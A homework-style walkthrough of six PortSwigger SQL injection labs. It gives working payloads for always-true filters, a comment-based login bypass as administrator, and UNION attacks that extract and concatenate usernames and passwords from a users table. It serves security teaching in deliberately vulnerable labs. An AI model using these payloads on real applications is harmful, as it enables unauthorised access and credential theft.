# Homework answers: SQL injection (Easy)

In the queries below, everything after `--` is a comment, so the database ignores it.

## 1. Retrieve hidden data

Lab: https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data

**Goal:** show all products, both released and unreleased.

**Original query:**

```sql
SELECT * FROM products WHERE category = 'Corporate gifts' AND released = 1
```

The value of `category` comes from the URL, so we can change it.

**Step 1: Test for SQL injection with a single quote**

URL: `/filter?category='`

```sql
SELECT * FROM products WHERE category = ''' AND released = 1
```

Result: an error. The extra quote breaks the query, so our input is being read as SQL.

**Step 2: Comment out the rest of the query**

URL: `/filter?category='--`

```sql
SELECT * FROM products WHERE category = ''--' AND released = 1
```

Result: no error, but no products. The query is valid again, but no product has an empty category.

**Step 3: Make the condition always true**

URL: `/filter?category='+OR+1=1--`

```sql
SELECT * FROM products WHERE category = '' OR 1=1--' AND released = 1
```

Result: all products are shown.

**Why it works:** `1=1` is true for every row, so every product matches. The `--` removes `AND released = 1`, so unreleased products are included.

## 2. Login bypass

Lab: https://portswigger.net/web-security/sql-injection/lab-login-bypass

**Goal:** log in as `administrator` without knowing the password.

**Original query (assumed):**

```sql
SELECT * FROM users WHERE username = 'administrator' AND password = '...'
```

**Input:**

- Username: `administrator'--`
- Password: leave it blank. If the form requires a value, type anything.

**Query after injection:**

```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = ''
```

**Why the password check disappears:** the `'` closes the username text, and `--` turns the rest of the line into a comment. The database only runs this:

```sql
SELECT * FROM users WHERE username = 'administrator'
```

It finds the administrator, and the application logs us in.

## 3. UNION: retrieve data from other tables

Lab: https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables

**Goal:** get the usernames and passwords from `users`, then log in as `administrator`.

**We know:** there is a table `users` with the columns `username` and `password`.

**Original query (assumed):**

```sql
SELECT column1, column2 FROM products WHERE category = 'Lifestyle'
```

`UNION` adds the results of a second `SELECT` to the first. Both must have the same number of columns, with matching data types.

**Step 1: Find the number of columns**

Increase the number until you get an error:

| `category` value          | Result |
| ------------------------- | ------ |
| `Lifestyle'+ORDER+BY+1--` | Works  |
| `Lifestyle'+ORDER+BY+2--` | Works  |
| `Lifestyle'+ORDER+BY+3--` | Error  |

There is no column 3, so the query has **2 columns**.

**Step 2: Check that both columns accept text**

URL: `/filter?category=Lifestyle'+UNION+SELECT+'abc','def'--`

Result: no error, and `abc` and `def` appear on the page. Both columns accept text.

**Step 3: Get the usernames and passwords**

URL: `/filter?category=Lifestyle'+UNION+SELECT+username,password+FROM+users--`

```sql
SELECT column1, column2 FROM products WHERE category = 'Lifestyle'
UNION
SELECT username, password FROM users--'
```

Result: the usernames and passwords appear on the page with the products.

**Step 4: Log in**

Find the password for `administrator` in the list and use it on the login page.

**Why it works:** the page shows every row the query returns. `UNION` adds the rows from `users` to those results.

## 4. Determine the number of columns

Lab: https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns

**Goal:** find out how many columns the query returns, so a `UNION` attack will work later.

A `UNION SELECT` only works if the second query has the **same number of columns** as the first. We use `NULL` because it fits any data type, so we only test the count, not the types yet.

Use Burp Suite to intercept the request and change the `category` parameter.

**Add one `NULL` at a time until the error disappears:**

| `category` value                  | Result |
| --------------------------------- | ------ |
| `'+UNION+SELECT+NULL--`           | Error  |
| `'+UNION+SELECT+NULL,NULL--`      | Error  |
| `'+UNION+SELECT+NULL,NULL,NULL--` | Works  |

**Why it works:** each wrong number of columns gives an error. The first value that works tells you the column count. Here the query returns **3 columns**.

## 5. Find a column containing text

Lab: https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text

**Goal:** find which column can hold text, so we can read usernames and passwords later.

**We know:** the query returns 3 columns (checked with `'+UNION+SELECT+NULL,NULL,NULL--`).

Use Burp Suite to change the `category` parameter. The lab gives you a random value to test with, for example `abcdef`.

**Swap one `NULL` for the text value at a time:**

| `category` value                      | Result                            |
| ------------------------------------- | --------------------------------- |
| `'+UNION+SELECT+'abcdef',NULL,NULL--` | Error                             |
| `'+UNION+SELECT+NULL,'abcdef',NULL--` | Works, `abcdef` shows on the page |
| `'+UNION+SELECT+NULL,NULL,'abcdef'--` | —                                 |

**Why a UNION fails when text lands in a number column:** every column in a `UNION` must have a matching data type top and bottom. If the original column is a number and you put text (`'abcdef'`) there, the database cannot combine them and returns an error. The column that accepts the text is the one you use for the data. Here it is **column 2**.

## 6. Retrieve multiple values in a single column

Lab: https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column

**Goal:** get the username **and** password together, even though only one column can hold text.

**We know:** the query returns 2 columns, and only one of them holds text.

**Step 1: Confirm which column holds text**

URL: `/filter?category='+UNION+SELECT+NULL,'abc'--`

Result: `abc` shows on the page. Column 2 holds text; column 1 does not.

**Step 2: Join username and password into that one column**

URL: `/filter?category='+UNION+SELECT+NULL,username||'~'||password+FROM+users--`

```sql
SELECT column1, column2 FROM products WHERE category = '...'
UNION
SELECT NULL, username || '~' || password FROM users--'
```

Result: each row shows `username~password`, for example `administrator~s3cret`.

**Why it works:** `||` joins text together in SQL. We glue the username, a `~` separator and the password into one piece of text, so all of it fits in the single text column. The `~` just makes the two values easy to tell apart.
